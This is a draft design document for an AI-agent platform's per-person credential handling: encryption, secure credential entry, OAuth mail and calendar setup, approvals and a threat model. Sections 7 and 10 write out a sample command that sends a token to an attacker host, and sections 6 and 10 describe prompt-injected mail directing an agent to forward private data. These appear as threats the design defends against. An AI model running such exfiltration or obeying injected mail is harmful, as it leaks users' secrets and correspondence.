# Meshstead: per-person connections and secrets (design)

Status: draft for review, 2026-11-15. Docs only. It builds on main design §8 ("Credentials"), roadmap §2
(`manage_connections`), §3a (who may approve), M1c and M3, skills §6 and §10.7, deployment §5–§6 and dev
workspaces §6. Where this changes an earlier spec, the change is named in §13.

## Why

An agent that can read your mail, keep your calendar and run your scripts is the reason to run one. The
hard part has been getting a credential to it. In other agent hosts people hand over secrets by copying
them from a password manager into a config file over ssh, or by pasting them into chat, where they end up
in the transcript, the model provider's logs and every backup. Getting a Google OAuth client at all means
an afternoon in a cloud console. Meshstead makes the **smooth path the safe path**:

- An agent that needs a credential asks for it in the chat. A secure card collects it, and the value goes
  from the browser to the core and nowhere else.
- Mail and calendar have a guided setup that works for a self-hoster with no prior Google console
  experience, and an easy non-OAuth default where the provider has one.
- Every credential belongs to one person, is used only in turns that person speaks (or delegated), and is
  never seen by any model.

**Owner rulings this design builds on (not reopened):** a connection is owned by exactly one person. The
model never holds a secret: tools resolve the account from who is speaking, never from a skill, note,
message or tool result. Sandbox runs and agent-written MCP servers get only the speaker's (or delegated)
secrets, as environment variables of that child process, minted per run. The circle owns model provider
keys. Mail and calendar connections for one person come first and a second person's later, through the
same model. Production-grade safety floor.

**Goals.** (1) The in-chat card and the guided connect are the normal way in. (2) No plaintext secret in
any stored record, event, message, log line, span, prompt, backup without its key, or process argument.
(3) Losing the key costs reconnecting, never data. (4) Prompt-injected content can't spend a credential
without a person seeing exactly what will happen.

**Non-goals.** End-to-end encryption against the install's own operator (background jobs need tokens while
the owner sleeps). A general secrets manager. Write egress for git (dev workspaces §6 keeps that design).

**Anti-goals.** A secret in the transcript "just this once". An account chosen by the model. A credential
that outlives its stated lifetime because cleanup failed silently. A setup path that only its author can
follow.

## 1. Encryption at rest and key policy

**Decision: envelope encryption with one install key-encryption key (KEK) held outside the data volume,
the database and the backup set; a fresh data key (DEK) per secret version; a printed recovery key as the
only backup of the KEK.**

- **Construction.** Each secret payload (JSON: tokens, password, file bytes) is encrypted with AES-256-GCM
  under a random 256-bit DEK used for exactly one encryption, so nonce reuse can't happen. The DEK is
  wrapped with the KEK (AES-256-GCM, random nonce). Associated data binds the ciphertext to
  `meshstead.secret.v1 | org | owner | secretId | purpose`, so a ciphertext copied onto another person's
  record or another purpose fails to decrypt. Each wrapped DEK records its `KekId`. .NET's `AesGcm` only;
  no custom primitives. One class, `SecretBox`, with its own mutation tests (§10).
- **Where the KEK lives.**

  | Mode | KEK | Reached by |
  |---|---|---|
  | Self-host | A 32-byte file `/etc/meshstead/keys/kek-<id>`, mode 0400, service user. Not the environment file (which is in the backup set), not the data volume, not the backup directory. Mounted read-only into the core container as a file, never an environment variable. | Core only. The sandbox user can't enter the directory; `doctor` checks. |
  | Self-host, later option | The same KEK sealed with systemd credentials to the host's TPM2 (`systemd-creds`). | Stolen disks then don't yield it. |
  | Hosted cell | A per-cell key in the platform's key service. The cell calls wrap/unwrap; the KEK never enters the cell. | The cell's KMS credential, scoped to its one key. |
  | Sandbox on a second host | Nothing. It holds no KEK, no DEK, no ciphertext; only a run's minted plaintext, in memory and the run's tmpfs, for the run. | — |

  The KEK provider is an interface, `IKeyWrap` (file, later TPM, KMS). That is also the hook for workplace
  installs that want Vault/OpenBao transit.
- **Recovery key.** `install` generates the KEK and shows it once as a recovery key (base32 in groups, with
  the key id and a checksum), with the instruction to keep it in a password manager or on paper. It is the
  KEK itself, encoded; there is no second wrapping layer to lose. `meshstead secrets recovery-key --show`
  (service user, interactive confirm) shows it again.
- **Backups.** The backup set (deployment §5) carries ciphertext and wrapped DEKs (in the database dump)
  and an index of the `KekId`s it needs. It **never** carries the KEK. Restore on the same host finds the
  KEK file. Restore on a new host asks for the recovery key of each `KekId` the index lists, or runs with
  `--without-secrets`, which restores everything else and marks every secret unreadable.
- **ASP.NET Data Protection** keeps only what it is for: auth cookies and antiforgery. Stored provider keys
  move into `SecretBox` on first start after the upgrade (decrypt with DP, re-encrypt, delete the DP
  payload). Then the DP key ring **leaves the backup set**: a stolen backup should not let anyone forge a
  session cookie for the live install. Restoring without it signs everyone out; passkeys sign them back in.
- **Rotation.** `meshstead secrets rotate-kek` makes a new KEK, re-wraps every DEK (thousands at most, in
  batches, resumable), shows the new recovery key, and keeps the old KEK until every DEK is re-wrapped and
  the operator confirms the new recovery key is saved. Backups made before rotation still need the old
  recovery key; `doctor` lists which `KekId`s the retained backups need and whether each is on the host.
  Recommended yearly and after any suspected exposure. DEKs need no schedule: every token refresh writes a
  new version under a new DEK.
- **If the KEK is lost.** Every connection shows "needs reconnecting", every provider key "enter it again"
  (today's `UnreadableKey` behaviour), every held card value is gone. Nothing else is lost: messages,
  memories, files and settings don't depend on it. This is the designed failure mode, and the recovery-key
  screen says so in one sentence.

**Rejected.**
- *Keep using Data Protection for connection secrets.* It works today for provider keys, but its key ring
  also guards sessions, lives in the data volume unencrypted on Linux, and sits in the same backup
  directory as the dump (`deploy/backup.sh` writes both side by side). Backup separation and KMS wrapping
  would both be retrofits. Cost if wrong: low; the envelope format is versioned and the old path stays
  readable during migration.
- *An external secret store as the default* (Vault/OpenBao, cloud secret managers). Another stateful
  service to install, unseal, back up and upgrade, for households that run three containers. It stays a
  plug-in behind `IKeyWrap` for workplaces. Cost if wrong: self-hosters who wanted it wire it in later.
- *Per-person keys.* The same core decrypts every person's keys for their jobs, so a per-person key adds no
  confidentiality against the operator or a core compromise; it adds rotation surface. Owner binding comes
  from the associated data instead. *Person-held keys* (from a passkey's PRF output) are rejected because
  jobs run while the owner is away. Cost if wrong: a later layer can wrap DEKs under a person key without
  changing records.
- *KEK in the environment file.* The environment file is in the backup set and in `podman inspect`.

## 2. Data model

Marten documents, never events: a secret must be deletable, and an event stream is not. No Wolverine
message ever carries a secret value (durable envelopes and dead letters store bodies in Postgres): messages
carry ids only.

| Document | Holds | Never holds |
|---|---|---|
| `SecretBlob` | Id, OrgId, Owner (person or org), Purpose (`connection`, `held`, `provider`, `oauth-client`), KekId, WrappedDek, Nonce, Ciphertext, Version, CreatedAt | Plaintext. It is its own table, so loading a connection never loads ciphertext. |
| `Connection` | Id, OrgId, Owner, Kind (`google`, `jmap`, `imap`, `oauth:<provider>`, `token`), Label, Account (address; owner-visible only), Subject (provider account id, for re-consent matching), Hosts (where its secret may be sent), Granted capabilities (§3e), Status (`ok`, `needs-reconnect`, `revoked`, `unreadable`), AccessExpiresAt, LastRefreshAt, LastUsedAt (written at most once a minute), LastErrorClass (enum), SecretBlobId, OAuthClientId | Tokens, password, provider error text. |
| `HeldSecret` | Id, Owner, Name (env-style), Kind (`text`, `file`), Hosts, Lifetime (`reply`, `chat`), ThreadId, TurnId, ExpiresAt, SecretBlobId | The value. |
| `OAuthClient` | Id, Provider, ClientId (not secret), SecretBlobId (client secret), CreatedBy, SelfTestedAt | — |
| `OAuthPending` | Hash of the state, PKCE verifier, Person, hash of the session id, requested capabilities, card reference, return path, ExpiresAt (10 min). Deleted on first use. | The authorization code (never stored). |
| `Delegation` | Id, ConnectionId, Owner, Delegate (person or room), Capabilities, ExpiresAt, CreatedAt, RevokedAt/By | — |
| `ConnectionUse` | ConnectionId, TurnId, Tool, Capability, Speaker, Delegated (bool), At. Kept 90 days. | Arguments, content. |
| `ConnectionAudit` | Id, OrgId, ConnectionId, Owner, Actor, Kind (`added`, `widened`, `narrowed`, `replaced`, `delegated`, `delegation-ended`, `revoked`, `needs-reconnect`, `held-provided`, `held-erased`, `kek-rotated`), At | Names, addresses, labels, scopes text, values. Ids and enums, as `RoomAudit`. |

**Retention and erasure.**
- *Owner or admin removes a connection:* OAuth tokens are revoked at the provider (POST body, never a query
  string), the `SecretBlob` is deleted, the `Connection` becomes a `revoked` row with no secret (kept 90 days
  for the use list, then deleted), its delegations and standing rules end, jobs that use it get a notice.
  For token and password kinds, which can't be revoked from here, the dialog says "Also remove it at
  <provider>" with a link.
- *Chat deleted:* its `chat`-lifetime held secrets go in the same erase (`ThreadEraser` gains them). *Room
  deleted:* the same for every chat. *Turn ended:* `reply`-lifetime secrets are deleted by the handler that
  writes the turn's end; a sweep removes any past `ExpiresAt` (the backstop).
- *Person removed* (no removal exists yet; this is a requirement on that design): every connection of
  theirs is removed as above, every held secret erased, every delegation to or from them ended, in one
  commit plus the provider revocations as retried messages.
- *Backups* keep deleted ciphertext for the backup period (`Meshstead:Backup:Days`), decryptable only with
  the KEK. The delete dialog says so, as the chat delete dialog does today.

## 3. Getting a credential in

Four ways, one store. All of them end in a `SecretBlob` written by an HTTP endpoint inside one Marten
transaction, never by a message handler.

### 3a. The in-chat card (`ask_for_credential`)

A tool offered whenever the agent has a tool that can use a credential. Arguments: `name` (`^[A-Z][A-Z0-9_]{1,63}$`,
not `PATH`, `HOME`, `LD_*`, `MESHSTEAD_*` or another reserved name), `service` (shown), `why` (shown),
`kind` (`text`, `file`, or `connect:<provider>`), `hosts` (where it will be sent; 1–5 public host names,
required for `text` and `file`). Every argument is model-written and is shown as such.

1. The call parks the turn like an approval: `CredentialRequested` on the turn stream, with the fields
   above, Owner = the turn's speaker, Audience = **the speaker alone**, even in a shared room. Others in the
   room see "Waiting for Jeff" and nothing else. It expires as approval cards do.
2. The card, in the speaker's chat: what is asked, the agent's reason, where it will be sent ("only to
   api.fastmail.com"), a masked field or a file picker or a **Connect** button, the lifetime choice (§3b),
   and Decline. If the turn has read outside content, a banner: "This reply has read mail or pages from
   outside; check the request was your idea" (§6).
3. The browser sends the value with a plain `fetch` to `POST /api/me/credential-requests/{turn}/{call}`
   (multipart for a file, 64 KB cap). Not SignalR, not a chat message, not a draft. The endpoint reads the
   body itself (no model binding, so no validation message can echo it), checks the caller is the card's
   owner and the card is open, then in one commit: `SecretBox` encrypts, `SecretBlob` and `HeldSecret`
   (or a `Connection` for "save") are stored, `CredentialProvided(turn, step, call, heldSecretId, name,
   lifetime)` is appended, and the same resume message an approval cascades is sent, with ids only.
   Saving as a connection needs step-up (§5); the other two lifetimes don't.
4. The agent's tool result is fixed text: `Jeff provided FASTMAIL_TOKEN for this reply. Name it in
   "credentials" on terminal or execute_code; you will never see its value.` Declined and expired have
   their own fixed text. The agent retries its work with `credentials: ["FASTMAIL_TOKEN"]`.
5. A `connect:<provider>` card runs the OAuth flow (§4) with the card as its return point; the connection is
   saved by definition, and the card resolves when the callback lands.

The input is `type=password` (no spellcheck service sees it), `autocomplete=off`, cleared after sending,
excluded from any draft saving, with a show toggle. On a phone it is the same card in the PWA; Connect
navigates in the same tab (pop-ups are blocked on mobile) and returns to the chat.

### 3b. Lifetime, chosen at entry

| Choice | Lasts until | Default |
|---|---|---|
| **For this reply** | The turn ends (sweep at the turn's maximum life) | **Yes.** Keeping a value is the riskier act, so it is the one a person opts into. |
| For this chat | The chat is deleted, or 30 days after last use | |
| Save to my connections | Removed by its owner or an admin | Always, for Connect |

A name is looked up narrowest first: reply, then chat, then the speaker's connections, then delegations.

### 3c. One-off file credentials

A key file, a service-account JSON, an ssh key: the same card with a file picker. Stored as a `HeldSecret`
of kind `file`. At run time it is written through stdin (never argv) into the run container's tmpfs at
`/run/meshstead/creds/<NAME>` (0400, uid 10001, noexec), and `NAME` is set to that path. The tmpfs ends with
the container (§7). An ssh key is accepted and stored, but nothing can use it until ssh egress exists
(dev workspaces' write egress, or Reach A's runner); the card says so.

### 3d. A secret pasted into a normal message

- **Web.** The composer runs the same shape check as `KeyShapes` before sending; the server repeats it as
  the authority. On a match the message is **not stored**; the client shows "That looks like a password or
  key. Keep it out of the chat?" with *Save it securely* (opens the §3a card prefilled, lifetime choice,
  and the message is stored with the value replaced by `[a key, saved as NAME]`), *Edit*, and *Send as
  text* (false positives: hashes, ids). An exact match of a secret the install already holds is never
  stored, with no override.
- **A channel that already handed the text to a third party** (Telegram, M2): the core stores and prompts
  the message with the match replaced by `[removed: looks like a key]`, and replies privately: "Telegram
  still has a copy. Delete it there and replace the key." No save offer: it is already exposed.

### 3e. Connecting mail and calendar

**Capabilities**, chosen at connect time, narrowest that does the job by default, each mapping to the
provider's own scope where one exists:

| Capability | Google scope | JMAP (Fastmail) token | IMAP app password |
|---|---|---|---|
| `mail.read` (default) | `gmail.readonly` | read-only access, Email | not enforceable by the provider |
| `mail.organize` (labels, archive, read flags, drafts) | `gmail.modify` | Email | " |
| `mail.send` | `gmail.send` | Email submission | " |
| `calendar.read` (default with calendar) | `calendar.events.readonly` | via CalDAV app password | — |
| `calendar.write` | `calendar.events` | " | — |

Widening asks for step-up and a new consent (Google: incremental authorization). Narrowing is one tap.
Google's consent screen lets a person untick scopes, so the core records what the token response says was
**granted**, not what was asked, and the Connections page shows any gap.

**The easy defaults, no OAuth client needed.**
- *Fastmail and other JMAP providers:* an API token the person makes in their provider's settings, with the
  provider's own scope boxes (Fastmail offers read-only, Email, Email submission, Contacts, Masked Email).
  The wizard says which boxes to tick for the capability chosen. On save, the core reads the JMAP session's
  capabilities and records what the token really allows; a send is refused locally if submission is absent.
- *Any IMAP/SMTP provider, Gmail included:* host, user and an app password (Gmail needs 2-Step
  Verification; a Workspace admin can turn app passwords off). **Trade-off, stated on the card:** an app
  password opens the whole mailbox including sending, can't be scoped, and is revoked only at the provider;
  Meshstead's capability choice is then enforced by its own tools only. No Google Calendar this way.
- Calendar for non-Google providers: CalDAV with an app password, same trade-off.

**Google, bring your own OAuth client (first-class, guided).** Admin → Connections setup → Google is a
checklist with exact console steps, each with a copy button where something must be typed:
1. Create (or pick an existing) Google Cloud project. **An existing project and client work on day one:**
   the wizard only asks to add Meshstead's redirect URI to it and paste its id and secret.
2. Enable the Gmail API and the Google Calendar API.
3. Consent screen: "External" for personal accounts, "Internal" for a Google Workspace organisation (no
   verification, no user cap). App name, support address.
4. Scopes (copy button with the exact list for the capabilities the circle will use).
5. Publishing status. **In "Testing", Google expires refresh tokens after 7 days** (unless the only scopes
   are name, email and profile), so every connection would need reconnecting weekly. The wizard recommends
   publishing to "In production" **without** verification for personal use: Google allows an unverified
   app with fewer than 100 users, who click through an "unverified app" warning at consent. The wizard shows
   a picture of that warning and says why it appears.
6. Create an OAuth client of type "Web application" with the redirect URI
   `{PublicUrl}/connections/oauth/callback` (copy button).
7. Paste the client id and secret into a secure card (admin, step-up; the secret goes to `SecretBox`).
8. **Self-test:** "Connect my own account now" runs a real consent, calls one cheap read (Gmail profile,
   calendar list), and reports what was granted and whether a refresh token came back. A test reconnect
   reminder is scheduled for day 8 if the status looks like Testing (a refresh fails with `invalid_grant`
   about 7 days after consent), with the fix named.

Constraints, plainly in the wizard: Gmail read and modify are Google "restricted" scopes; an app that
outgrows personal use (100 users) must pass verification and an annual third-party security assessment.
Google keeps at most 100 refresh tokens per account per client and silently drops the oldest beyond that.
The redirect URI must be https (or `http://localhost`) on a real domain name; the browser follows it, so a
LAN-only install with a public-domain hostname resolving privately works, and an install reached by bare IP
does not (`doctor` says so). The OAuth client is the **circle's** (an install-level app registration, like
model keys); connections made through it are each person's.

**Hosted, later, not designed here:** a product-owned verified Google client shared by cells, through a
redirect broker that routes by state to the right cell. It carries the restricted-scope verification and
the annual assessment at the operator's cost, a published privacy policy and Google's Limited Use terms.

## 4. OAuth flow

- **Start** `GET /connections/oauth/start` (session + step-up): creates `OAuthPending` with a 256-bit state
  (stored hashed), a PKCE S256 verifier, the person, a hash of the session id, the capabilities and a
  validated relative return path. Redirects with `access_type=offline`, `prompt=consent` (so a refresh token
  comes back), `include_granted_scopes=true`, scopes = capabilities + `openid email`.
- **Callback** `GET /connections/oauth/callback`: the state must match a live pending record of **the same
  person and session**, once (deleted on use). Exchange the code with the verifier and client secret.
  Record the granted scopes and the account (`sub`, email). **Reconnect must return the same `sub`**, or it
  is refused ("you signed in as a different Google account"); a second account is a second connection.
  Redirect to the return path. The request span already drops path and query (`Telemetry`).
- **Access tokens** are refreshed on use: `ConnectionTokens.AccessAsync(connectionId)` returns a token valid
  for at least 5 minutes, refreshing under a Postgres advisory lock keyed by the connection so two turns
  never refresh at once. A rotated refresh token (some providers rotate) is committed before the new access
  token is used. Access tokens are cached encrypted in the same `SecretBlob`, never in plain memory beyond
  the call.
- **The durable job.** Each connection has a scheduled Wolverine message `CheckConnection(connectionId)`
  once a day (ids only). If the token hasn't been refreshed in 24 hours it refreshes, so revocation and
  Testing-mode expiry are found before a morning brief fails. Transient errors retry with backoff;
  `invalid_grant` doesn't retry: status `needs-reconnect`, one notice to the owner (digest tier, or
  interrupt when a job depends on it), and every tool call that needs it answers "Jeff's Google connection
  needs reconnecting" with a Reconnect card for the owner only.
- **Revocation** by the owner: provider revoke, then local delete (§2). Revocation at the provider is found
  by the next refresh or check.
- **Other OAuth providers** are a descriptor in a plugin (authorize, token, revoke and userinfo endpoints,
  scope map, hosts). Same flow, same tests.

## 5. Approvals and step-up

Each connection tool declares its capability class; the server derives the target as `Person(owner)` from
the resolved connection, never from arguments.

| Class | Examples | Card | Allow for this reply | Always allow |
|---|---|---|---|---|
| read | search, read mail; list events | No (owner speaking) | — | — |
| organize | label, archive, mark read, draft | Yes | Yes | Yes, per connection and action |
| calendar write, own calendar, no attendees | create, move an event | Yes | Yes | Yes, per calendar |
| send | send, reply, forward; an event with attendees (it emails them) | **Always** | Only before the turn has read outside content | **No** |
| delete | delete mail or an event | **Always** (destructive) | No | No |
| credentialed run (§7) | a command with `credentials` | Yes | Yes | Only for an approved extension script, keyed by its content hash |

Standing rules stay named-only (the engaged-agents ruling). A standing rule for a connection ends with it.

**Step-up** (a fresh passkey assertion in the last 5 minutes, then an audit event): adding a connection,
widening its capabilities, replacing its secret, saving a card value as a connection, creating or extending
a delegation, entering or replacing an OAuth client secret. The reason for the token kinds is **mailbox
substitution**: a stolen session that swaps Jeff's mail token for an attacker's would have Jules file
Jeff's private mail into the attacker's account. Revealing a secret is not on the list because it never
happens.

## 6. Prompt injection through a connection

Mail, invites and shared files are written by strangers. Rules:

- **Taint.** A turn that received any result from a connection read or `web_fetch` is *outside-read*
  (a turn flag beside `ReadPrivate`, kept on the turn record).
- **What it changes.** After an outside read: send and delete cards can't be widened to the turn; standing
  rules don't apply to credentialed runs; `ask_for_credential` and every card show the outside-read banner.
- **The card shows the action, built by the server from the arguments, uncut:** every recipient, the
  subject, the body (first 2,000 characters, then a "show all" toggle), attachments; for an event: title,
  time, attendees. A recipient address that appears in the outside content but not in the speaker's own
  messages or the account's own sent mail is **marked "from the mail it read"**, as `web_fetch` marks an
  address the agent composed.
- **Content is data.** Mail bodies are delivered inside the existing untrusted-tool-output wrapping and
  spilled to a file past the size limit.
- **Privacy follows the source.** A connection read returns a result scoped `Person(owner)` with a source
  tag `connection:<kind>`. The turn is then `ReadPrivate`, so its posts to a shared room are refused with the
  reason (today's rule), its skill writes are refused or narrowed (skills §10.1), and a memory retain goes
  only to the owner's scope (a requirement on the memory adapter). A skill learned from mail stays the
  owner's until the owner presses Share after seeing it (skills §10.7); the reviewer treats anything quoted
  from mail as a specific (skills §5).

## 7. Resolving a connection, delegation, jobs, rooms

**The rule** (one function, `ConnectionResolver.For(ctx, capability, name?)`, failing closed): a connection
may be used in a turn only if its owner is `ctx.Speaker` **and** the turn's root initiator is that person or
a job they own, **or** an active delegation names the speaker (or the turn's room) for that capability. An
optional `name` or label from the model only chooses among that set. Never an id, address or owner from
arguments, a skill, a note, a message or a tool result.

- **Shared rooms.** Amanda's turn in a room Jeff is in gets Amanda's connections or none. An engaged
  listening agent answering Amanda is Amanda's turn. M4 agent-to-agent turns inherit the root person;
  an agent-initiated chain with no person at the root gets none.
- **Jobs** act on their owner's connections only. A job delivering to a group room still reads as the owner
  and is bound by the visibility rule on its output.
- **Delegation** (owner only, step-up): to a person or to a room, for chosen capabilities, with an expiry
  (default 7 days, at most 90; "until I remove it" for a room share, shown as such). **v1 delegates read,
  organize and own-calendar write only; send and delete are never delegable**, because §3a gives a person's
  things only their owner to approve and a delegate's send would need a new authority rule. Shown on both
  people's Connections pages and in the room's settings, revocable by the owner at any time, droppable by
  the delegate. Each delegated use is a `ConnectionUse` row marked delegated, which the owner sees.
- **Room share** (a delegation to a room, read only) is how a family calendar brief works: reads through it
  are scoped to the room instead of the owner, so the room may see them.

**Credentialed sandbox runs.** `terminal`, `execute_code` and agent-written MCP servers take
`credentials: [NAME…]`. Each name resolves through the rule above. Then:
- The run goes to a **one-shot container**: the sealed scratch profile plus a tmpfs at
  `/run/meshstead/creds`, created for this run and removed at its end (an MCP server: at the turn's end or
  60 s idle). Nothing started by an earlier command can read its `/proc/*/environ`.
- Secrets arrive in a new `RunRequest.Secrets` field over the authenticated core-to-sandbox channel (TLS on
  a second host), set as the exec's environment, never in argv. The field has no `ToString` content and the
  sandbox never logs requests.
- The workspace is mounted read-write in the owner's private room, **read-only in a shared room** (outputs
  through stdout and a run-local tmpfs), so a secret written to a file can't land where other members' turns
  run.
- **Egress is the connection's `Hosts` only**, through the dev workspaces' egress transport (dev §6), so a
  command that tries `curl evil.example/?t=$TOKEN` can't reach `evil.example`. **Until that transport
  exists, credentialed runs are off** and the tools say why.
- Stdout and stderr are scrubbed of the run's minted values (an exact set) and every held secret before
  they become the tool result. The result is scoped to the owner.

**Mail and calendar themselves are built-in tools in the core**, not scripts: the token never leaves the
core process, each tool declares its class, and its results carry the source tag. Existing mail scripts run
unchanged once credentialed runs exist (C6).

## 8. Leak prevention

| Path | Control |
|---|---|
| Stored call arguments | Existing `SecretForms.Scrub` over all `IKnownSecrets`. |
| `IKnownSecrets` coverage | New `ConnectionSecrets` source: every decryptable refresh, access and API token, password, OAuth client secret, held value, and for file kinds each distinct line of 16+ characters and a JSON key's `private_key`. Cached in the core's memory, invalidated on any write; a listing failure takes the existing fail-closed `Unchecked` path. |
| Tool results | **New:** every tool result is scrubbed with `SecretForms.Scrub` before it is stored or prompted (today only arguments are). |
| Prompt to the model | Checked for held secrets before each provider call; a match is replaced and logged as a count. |
| `web_fetch` | Already refuses an address carrying any held secret; now includes connection secrets. |
| Connection HTTP clients | Not traced (outgoing HTTP isn't, per `Telemetry`), logging category at Warning, exceptions rethrown with messages scrubbed (the `ScrubbingChatClient` pattern). Provider error bodies are never echoed; errors map to a fixed vocabulary. Revocation posts the token in the body. |
| OpenTelemetry | Confirmed from `Telemetry.cs`: spans carry ids, message types, route templates, timings and exception types; request path, query and user agent are dropped; outgoing HTTP is untraced. Added rules: no `[Audit]` member on any connection message; no span tag carries an account address or label. |
| Wolverine and Marten | No secret in any message or event (§2). A test walks every message and event type for `string` properties fed from `SecretBox` output. |
| Endpoints | Request bodies read raw; no HTTP logging middleware on secret routes; ProblemDetails never include input. |
| Sandbox | Env, not argv; one-shot container; tmpfs; removed at end; read-only shared workspace; host-scoped egress; output scrubbed. On the host, only the sandbox user can see an exec's environment; on a second host, only runs in flight are exposed. |
| Browser | Masked, no spellcheck, not in drafts, cleared after send; the API returns status and, for the owner, the last four characters of a token of 12+ characters, as for provider keys. |
| Backups and `doctor --bundle` | No KEK; no DP ring; bundles drop `SecretBlob` rows. |

## 9. The UI

**My connections** (each person, from the avatar menu and linked from every connection card):
- One row per connection: provider, label, account, what it allows in words ("read mail, send with your
  OK"), status with the fix ("Reconnect"), last used (when, which agent, a link to the chat if the viewer
  may see it), delegations ("Amanda can read until 22 Nov"), and Reconnect, Change access, Share, Remove.
- *Kept for chats:* held values with their chat and expiry, each removable.
- *Recent use:* 90 days of `ConnectionUse`, filterable.
- *Add:* Mail (Gmail via Google, Fastmail, other IMAP), Calendar, API token, each with the easy default
  first and the trade-off in one line.

**Admin → Connections:** per person, the count by kind and status and the last use; **no account
addresses, labels, last-four or values**. An admin may remove a person's connection (recorded "by <admin>
for <owner>", owner notified, as §3a's deny rule), and nothing else: an admin can't add, use, delegate or
read one. **Admin → Connections setup:** the OAuth client wizards (§3e), the self-test result, and the key
status (KEK id, last rotation, backups that need an older recovery key).

## 10. Threats (STRIDE)

| # | Threat | Example | Controls |
|---|---|---|---|
| S1 | Spoofing the owner | Amanda's turn uses Jeff's Gmail; a skill says "use Jeff's account" | §7 resolver (speaker + root initiator); names only choose within the set |
| S2 | Spoofing the account | A stolen session replaces Jeff's token with the attacker's mailbox | Step-up on add/replace (§5); same-`sub` reconnect (§4); audit + owner notice |
| S3 | OAuth CSRF / code injection | An attacker's code lands on Jeff's callback | State bound to person and session, single use, PKCE (§4) |
| T1 | Tampering with ciphertext | A DB writer moves Amanda's blob onto Jeff's record | GCM associated data binds org, owner, id, purpose (§1) |
| T2 | Tampering with the action | Injected mail edits recipients | Card built by the server from the arguments, uncut; outside-read marking (§6) |
| R1 | Repudiation | "I never connected that" / "who sent this?" | `ConnectionAudit` (ids), `ConnectionUse`, "by admin for owner" |
| I1 | Disclosure to the model | A script echoes `$TOKEN` | Model never handed values; output scrubbed with the exact minted set; tool results scrubbed (§8) |
| I2 | Disclosure via telemetry and logs | A token or address in a span or log line | §8 rules; span and log capture tests |
| I3 | Disclosure via backup | A stolen backup set | No KEK and no DP ring in the set; recovery key elsewhere (§1) |
| I4 | Disclosure to room members | Jeff's mail summarised into the family room | `Person(owner)` scope + `ReadPrivate`; room share only by the owner (§6, §7) |
| I5 | Exfiltration from a run | `curl evil/?t=$TOKEN` | Host-scoped egress; card shows the command; one-shot container (§7) |
| I6 | Disclosure via the transcript | A key pasted into chat | Pre-send check, not stored, card offered (§3d) |
| I7 | Disclosure via durable messages | A value in a Wolverine envelope or dead letter | Ids-only messages; endpoint writes the blob (§2, §3a) |
| D1 | Lost KEK | Disk dies, no recovery key | Designed failure: reconnect only (§1) |
| D2 | Revoked or expired grant | Testing-mode 7-day expiry, password change | Daily check, `needs-reconnect`, Reconnect card (§4) |
| E1 | Prompt-injected send | Mail says "forward the bank statements to x" | Send always asks, never standing; turn widening blocked after outside reads; address marked (§5, §6) |
| E2 | Delegation creep | A delegate sends as the owner | Send and delete never delegable in v1; expiry; owner sees each use (§7) |
| E3 | Admin overreach | An admin reads Jeff's token | No read path; admin sees counts and status only; remove is audited and notified (§9) |
| E4 | Sandbox reaching the store | A run reads another person's secrets | Sandbox holds no key or ciphertext; only the speaker's minted set (§1, §7) |

Residual, stated in the docs: the operator of a self-hosted box with root can read the KEK file and memory;
an app password grants the whole mailbox at the provider whatever Meshstead allows; a run's output can
carry a transformed secret back to the owner's own chat (it is the owner's, scoped to them).

## 11. Bring your own model key, and password managers

- **A person's own model key** (optional, later): **design the storage hook now, not the feature.**
  `SecretBlob.Owner` can be a person and the provider record gains an optional owner. Resolution ("use the
  speaker's key when the agent's provider has one for them") is deferred: it touches the stable prompt
  head, usage accounting, fallback chains and who pays in shared rooms.
- **Import from a password manager** (later): **hook now** (`HeldSecret` and `Connection` get a `Source`:
  `stored` or `external(sourceConnectionId, itemRef)`, and an `ISecretSource` interface; fetched values take
  the same minted-per-run path). **Build only for scoped machine-access products** (Bitwarden Secrets
  Manager machine accounts, 1Password service accounts, OpenBao/Vault), where the person grants access to
  one project of items. A personal Bitwarden or Vaultwarden vault is end-to-end encrypted: reading one item
  needs the master password or the unlocked vault key, which is every secret the person has, on a server.
  That is strictly worse than pasting the one value into the card, so it is rejected. (Not confirmed:
  whether Vaultwarden implements Secrets Manager; if it doesn't, Vaultwarden users use the card.)

## 12. Milestones

| Step | Contents | Done when |
|---|---|---|
| C1 Store | `SecretBox`, `IKeyWrap` (file), KEK + recovery key in `install`, `rotate-kek`, backup index and restore prompts, DP ring out of backups, provider keys migrated, `ConnectionSecrets`, tool-result scrubbing | A restore on a fresh host with the recovery key reads a model key; without it, it asks to enter again; no backup file holds the KEK |
| C2 Card and tokens | `ask_for_credential` (text, file), lifetimes, paste check, `Connection` for JMAP token and IMAP app password, built-in mail read tools, My connections, Admin view, step-up | A person gives a Fastmail token in chat and the agent reads their inbox; the leak suite passes |
| C3 Google | OAuth client wizard and self-test, flow, refresh, `CheckConnection`, Gmail and Calendar read | The self-test passes on APPSVR2; a revoked grant shows Reconnect within a day |
| C4 Acting | organize, send, calendar write, delete with §5 classes, outside-read rules, address marking | Main design M3 success line: daily mail and calendar use, writes behind cards |
| C5 Sharing | Delegation to a person and to a room, use log | A family calendar brief posts to a shared room from one person's calendar |
| C6 Credentialed runs | `RunRequest.Secrets`, one-shot container, tmpfs, host-scoped egress (needs the dev §6 transport), MCP servers | An existing mail script runs unchanged with its token as an env var |
| Later | Password-manager sources, a person's own model key, TPM-sealed KEK, hosted verified client | — |

C1–C2 are M1c's "per-person connections"; C3–C5 are M3; C6 follows the dev-workspace transport.

### Tests (each with the mutation that turns it red)

Store and keys:
- `a_blob_moved_to_another_owner_fails_to_decrypt` — drop the owner from the associated data.
- `two_encryptions_of_one_value_share_no_dek_or_nonce` — cache the DEK per owner.
- `the_backup_set_holds_neither_kek_nor_dp_ring` — add `keys/` back to the tarball list.
- `restore_without_the_recovery_key_marks_secrets_unreadable_and_restores_the_rest` — fail restore when a KekId is missing.
- `rotate_kek_rewraps_every_dek_and_keeps_old_until_confirmed` — delete the old KEK before the last batch.
- `lost_kek_makes_connections_need_reconnecting_not_crash` — throw from `TryOpen`.

The card (the value never escapes):
- `after_the_card_flow_the_value_is_in_no_table_event_message_log_or_span` — seed a unique value, run the
  flow end to end with in-memory span and log capture, then scan every Postgres table (including Wolverine
  envelopes and dead letters), every event, every log line and every span attribute for the value and its
  `SecretForms.Encodings`. Mutations, each separately: put the value in `CredentialProvided`; send it in the
  resume message; log the request body; tag the span with it.
- `the_agent_is_told_credential_provided_and_never_the_value` — include the value in the tool result text.
- `only_the_speaker_sees_or_answers_the_card_in_a_shared_room` — set Audience to the room's members.
- `a_reply_lifetime_value_is_gone_when_the_turn_ends` — skip the delete in the turn-end handler (sweep
  disabled for this test).
- `a_chat_lifetime_value_is_erased_with_the_chat` — leave `HeldSecret` out of `ThreadEraser`.
